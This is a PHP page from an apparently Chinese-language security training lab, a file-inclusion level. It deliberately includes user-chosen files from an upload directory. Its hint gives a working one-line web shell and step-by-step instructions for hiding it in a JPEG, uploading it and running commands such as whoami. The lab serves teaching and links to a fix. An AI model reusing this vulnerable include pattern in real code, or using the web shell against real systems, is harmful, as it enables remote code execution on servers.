<?php
/**
 * 文件包含 · Level 3：固定前缀 uploads/ + 只取文件名
 * 场景：只允许包含「上传目录里的文件」，目录穿越被完全封死
 *       但它没有拦住「被包含的文件内容里有没有 PHP 代码」
 */

declare(strict_types=1);

require __DIR__ . '/../config.php';

$requested = (string) ($_GET['page'] ?? '');
$name      = $requested !== '' ? basename(str_replace('\\', '/', $requested)) : '';
$path      = UPLOAD_DIR . '/' . $name;

// 列出上传目录里已有的文件，方便直接点
$files = [];
foreach (glob(UPLOAD_DIR . '/*') ?: [] as $f) {
    if (is_file($f)) {
        $files[] = [basename($f), (int) filesize($f)];
    }
}

lab_header('文件包含 · Level 3：只能包含 uploads/ 里的文件', '场景：前缀固定 + basename，穿越封死了 —— 但你上传的图片还在里面');
?>

<section class="card">
  <h2>漏洞代码</h2>
<pre class="code">$name = basename($_GET['page']);              // 只取文件名，不允许目录
$path = UPLOAD_DIR . '/' . $name;             // 前缀固定成上传目录
include $path;                                // ← 但文件内容由用户提供</pre>
  <p class="meta">这关没有任何路径穿越问题，<code>../config.php</code> 会被 basename 削成 <code>config.php</code>，上传目录里没有这个文件。</p>
</section>

<section class="card">
  <h2>功能入口</h2>
  <form method="get" class="form">
    <label for="page">uploads 目录下的文件名</label>
    <div class="row">
      <input id="page" type="text" name="page" value="<?= h($requested) ?>" placeholder="poc.jpg" autocomplete="off">
      <button type="submit">加载</button>
    </div>
  </form>
  <?php if ($files): ?>
  <p class="meta" style="margin-top:12px">当前 uploads/ 里的文件（点一下直接包含）：</p>
  <p>
    <?php foreach ($files as [$f, $size]): ?>
    <a href="?page=<?= h(urlencode($f)) ?>"><code><?= h($f) ?></code></a>
    <span class="meta">(<?= (int) $size ?> B)</span>&nbsp;&nbsp;
    <?php endforeach; ?>
  </p>
  <?php else: ?>
  <p class="meta" style="margin-top:12px">uploads/ 还是空的 —— 先去 <a href="/upload/up-level4.php">上传 L4</a> 传一张图片马。</p>
  <?php endif; ?>
</section>

<?php
// ---------------- 到这里才开始执行 include ----------------
$output = '';
$error  = '';

if ($requested !== '') {
    // ================== 本关防线（路径穿越确实封住了） ==================
    // basename() 只保留文件名部分，../ 与绝对路径都被剥掉，
    // 前缀又固定成上传目录，所以只能包含 uploads/ 下的文件。
    // ================== 但留下的口子 ==================
    // 只要 uploads/ 里存在一个「内容含 <?php 的文件」（比如图片马），
    // include 就会把它当代码执行 —— 包含的危险从来不只在于穿越。
    // ==================================================================
    ob_start();
    try {
        $ok = is_file($path) ? @include $path : false;
        $output = (string) ob_get_clean();
        if (empty($ok)) {
            $error = '无法包含：' . $path . '（文件不存在，或先传个图片上来）';
        }
    } catch (Throwable $e) {
        ob_end_clean();
        $error = get_class($e) . ': ' . $e->getMessage();
    }

    lab_log('LFI-L3', $path, $output !== '' ? $output : $error);
}
?>

<section class="card">
  <h2>包含结果</h2>
  <?php if ($error !== ''): ?>
  <p class="err"><?= h($error) ?></p>
  <?php endif; ?>
  <pre class="out"><?= h($output === '' ? '（无输出）' : $output) ?></pre>
  <p class="meta">如果传的是图片马，前面的乱码是 JPEG 二进制被当成 HTML 输出，末尾那行命令回显才是关键。</p>
</section>

<?php
lab_hint(
    '<p>通关步骤（必须和上传关卡联动）：</p>'
    . '<ol class="steps">'
    . '<li>下载 <a href="/docs/demo.jpg" download>demo.jpg</a>，准备 <code>shell.php</code>（内容 <code>&lt;?php system($_GET[\'c\']); ?&gt;</code>）。</li>'
    . '<li>拼成图片马：<code>copy /b demo.jpg + shell.php poc.jpg</code>（Linux 用 <code>cat demo.jpg shell.php &gt; poc.jpg</code>）。</li>'
    . '<li>到 <a href="/upload/up-level4.php">上传 L4</a> 传 <code>poc.jpg</code> —— 后缀在白名单内、文件头是合法 JPEG，能过。</li>'
    . '<li>回到本页，填 <code>poc.jpg</code> 提交，URL 上再带 <code>&amp;c=whoami</code>。</li>'
    . '<li>页面先输出一堆 JPEG 乱码，末尾跟着命令回显 —— 说明文件里的 <code>&lt;?php ... ?&gt;</code> 被执行了。</li>'
    . '</ol>'
    . '<p>如果传的是普通图片，只会看到乱码 —— 说明「包含成功，但文件里没有可执行代码」。危害来自内容，不是路径。</p>'
);
?>

<section class="card">
  <h2>思考</h2>
  <p class="sub" style="margin-bottom:0">
    这一关故意做成「路径完全不可控」，就是想说明一件事：
    <strong>文件包含的危险 = 路径可控 + 被包含文件内容可控。二者得其一，都可能通向 RCE。</strong>
    这里路径不可控，但内容可控（上传目录），所以照样打通。修复见 <a href="/fix/include.php">修复对照</a>。
  </p>
</section>

<?php lab_footer(); ?>
